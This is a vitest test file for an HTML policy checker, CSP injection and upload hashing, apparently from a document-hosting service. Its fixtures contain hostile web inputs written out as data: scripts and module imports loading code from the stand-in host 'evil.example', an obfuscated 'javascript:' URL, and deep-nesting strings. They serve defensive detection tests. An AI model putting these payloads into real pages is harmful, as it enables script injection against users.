import { describe, expect, it } from "vitest";
import { parsePage } from "../src/anchors.ts";
import { CSP_META, DOC_CSP, RAW_CSP, checkHtml, injectCspMeta } from "../src/policy.ts";
import { contentHash, processUpload } from "../src/upload.ts";

const codes = (html: string) => checkHtml(html, "index.html").map((i) => i.code);

describe("HTML policy", () => {
  it("allows inline scripts, handlers, https stylesheets, icons and preconnect", () => {
    const html = `<!doctype html><html><head>
      <link rel="stylesheet" href="https://cdn.example.com/a.css">
      <link rel="icon" href="data:image/png;base64,AAAA">
      <link rel="preconnect" href="https://fonts.gstatic.com">
      <style>body{color:red}</style><script>console.log(1)</script></head>
      <body onload="x()"><button onclick="go()">Go</button><a href="https://x.dev">x</a><img src="https://x/y.png"></body></html>`;
    expect(checkHtml(html, "index.html")).toEqual([]);
  });

  it("rejects each forbidden construct with a stable code and line", () => {
    const html = [
      "<html><head>",
      '<script src="https://evil.example/x.js"></script>',
      '<meta http-equiv="Refresh" content="0;url=https://x">',
      '<base href="https://x/">',
      '<link rel="stylesheet" href="http://insecure/a.css">',
      '<link rel="prefetch" href="https://x/next">',
      "</head><body>",
      '<form action="/x"><input></form>',
      '<iframe src="https://x"></iframe><embed src="a.swf"><object data="a"></object>',
      '<a href=" JaVa\tScRiPt:alert(1)">x</a>',
      "</body></html>",
    ].join("\n");
    const issues = checkHtml(html, "index.html");
    expect(issues.map((i) => [i.code, i.line])).toEqual([
      ["external-script", 2],
      ["meta-refresh", 3],
      ["base", 4],
      ["disallowed-link", 5],
      ["disallowed-link", 6],
      ["form", 8],
      ["iframe", 9],
      ["embed", 9],
      ["object", 9],
      ["javascript-url", 10],
    ]);
    expect(issues.every((i) => i.path === "index.html")).toBe(true);
  });

  it("checks inside <template> and svg script hrefs", () => {
    expect(codes("<template><form></form></template>")).toEqual(["form"]);
    expect(codes('<svg><script href="https://x/y.js"></script></svg>')).toEqual(["external-script"]);
  });

  it("flags inline scripts that import remote code (best effort)", () => {
    expect(codes('<script type="module">import "https://evil.example/x.js"</script>')).toEqual([
      "external-script",
    ]);
    expect(codes("<script type=module>import { a } from 'https://evil/x.js'</script>")).toEqual([
      "external-script",
    ]);
    expect(codes('<script>import("//evil.example/x.js").then(m => m.run())</script>')).toEqual([
      "external-script",
    ]);
    expect(codes('<script>importScripts("https://evil/w.js")</script>')).toEqual(["external-script"]);
    expect(
      codes('<script type="module">import { x } from "./local.js"; const important = 1;</script>'),
    ).toEqual([]);
  });

  it("never throws on foreign-namespace templates or deep nesting", () => {
    expect(codes("<svg><template><p>x</p></template></svg>")).toEqual([]);
    expect(codes("<math><template><form></form></template></math>")).toEqual(["form"]);
    expect(codes("<div>".repeat(200_000))).toEqual(["too-deep"]);
    expect(codes("<div>".repeat(400))).toEqual([]);
  });
});

describe("upload pipeline", () => {
  it("reports too-deep Markdown instead of crashing", () => {
    const r = processUpload([{ path: "index.md", content: `${">".repeat(100_000)} deep` }]);
    expect(r.issues.map((i) => i.code)).toEqual(["too-deep"]);
  });

  it("hashes a length-prefixed encoding (no collisions via embedded separators)", () => {
    const a = contentHash([
      { path: "a.html", content: "x" },
      { path: "b.html", content: "y" },
    ]);
    const b = contentHash([{ path: "a.html", content: "x\0b.html\0y" }]);
    expect(a).not.toBe(b);
    expect(
      contentHash([
        { path: "b.html", content: "y" },
        { path: "a.html", content: "x" },
      ]),
    ).toBe(a);
  });
});

describe("document CSP", () => {
  it("allows inline scripts only, no remote scripts, no network, sandboxed raw", () => {
    expect(DOC_CSP).toContain("script-src 'unsafe-inline' 'unsafe-eval'");
    expect(DOC_CSP).not.toMatch(/script-src[^;]*(https:|\*|http:)/);
    expect(DOC_CSP).toContain("connect-src 'none'");
    expect(DOC_CSP).toContain("default-src 'none'");
    for (const d of ["form-action 'none'", "frame-src 'none'", "object-src 'none'", "base-uri 'none'"])
      expect(DOC_CSP).toContain(d);
    expect(RAW_CSP).toBe(`sandbox allow-scripts; ${DOC_CSP}`);
    expect(CSP_META).not.toContain("sandbox");
  });

  it("injects the meta as the first child of <head>, explicit or implied", () => {
    const firstInHead = (html: string) => {
      const page = parsePage(injectCspMeta(html));
      const head = page.document.documentElement.children[0];
      return head?.localName === "head" ? head.children[0]?.getAttribute("http-equiv") : null;
    };
    for (const html of [
      "<!doctype html><html><head><title>t</title><script>x()</script></head><body>b</body></html>",
      "<!doctype html><title>t</title><p>x",
      "<p>no head at all</p>",
      "<html><body onload=x()><p>x</p></body></html>",
      "<!-- c --><script>a()</script><head><title>x</title></head>",
      "",
    ]) {
      expect(firstInHead(html)).toBe("Content-Security-Policy");
    }
    const html = "<!doctype html><title>Plan</title><p>We ship on Monday.</p>";
    const page = parsePage(injectCspMeta(html));
    expect(page.text).toBe(parsePage(html).text); // invisible to anchoring
  });
});
